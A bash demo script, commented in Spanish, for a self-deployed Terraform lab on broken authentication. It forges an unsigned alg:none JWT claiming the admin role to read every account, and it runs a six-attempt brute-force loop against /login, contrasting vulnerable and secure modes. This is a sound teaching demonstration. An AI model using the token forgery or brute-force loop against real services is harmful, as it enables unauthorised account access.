#!/usr/bin/env bash
# Demo A07 - escalada de privilegios por token JWT sin verificar.
# Requiere: terraform aplicado, jq, openssl, curl.
set -euo pipefail

API="$(terraform output -raw api_url)"
MODE="$(terraform output -raw authorizer_mode)"
MAX_FAILS="${MAX_FAILS:-5}"   # debe coincidir con var.max_fails de Terraform
echo "API: $API   (authorizer: $MODE)"
echo

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

echo "=== 1) Login como usuario NORMAL (alice) ==="
TOKEN=$(curl -s -X POST "$API/login" -d '{"username":"alice","password":"alice123"}' | jq -r .access_token)
echo "Llamada con su token legitimo:"
curl -s "$API/accounts" -H "Authorization: Bearer $TOKEN" | jq -c .
echo "(Ve SOLO su cuenta)"
echo

echo "=== 2) Token FORJADO de admin (alg:none, SIN secreto) ==="
H=$(printf '{"alg":"none","typ":"JWT"}' | b64url)
P=$(printf '{"sub":"atacante","role":"admin","exp":9999999999}' | b64url)
FORGED="${H}.${P}."
echo "Llamada con el token forjado:"
curl -s "$API/accounts" -H "Authorization: Bearer $FORGED" | jq -c .
echo
echo "vulnerable -> devuelve TODAS las cuentas (escalada a admin)"
echo "secure     -> {\"message\":\"Forbidden\"} (firma no valida / alg:none rechazado)"
echo

echo "=== 3) Fuerza bruta contra /login (bloqueo + auditoria) ==="
echo "6 intentos con password INCORRECTA para alice:"
for i in $(seq 1 6); do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$API/login" \
    -d '{"username":"alice","password":"incorrecta"}')
  echo "  intento $i -> HTTP $CODE"
done
echo "Ahora login con la password CORRECTA:"
curl -s -o /dev/null -w "  HTTP %{http_code}\n" -X POST "$API/login" \
  -d '{"username":"alice","password":"alice123"}'
echo
echo "vulnerable -> siempre 401/200, sin bloqueo y sin logs (fuerza bruta libre)"
echo "secure     -> tras $MAX_FAILS fallos da 423 Locked aunque la pass sea correcta;"
echo "              cada intento queda auditado en CloudWatch Logs."
echo
echo "Para el 'despues':  terraform apply -var='authorizer_mode=secure'  y repite."
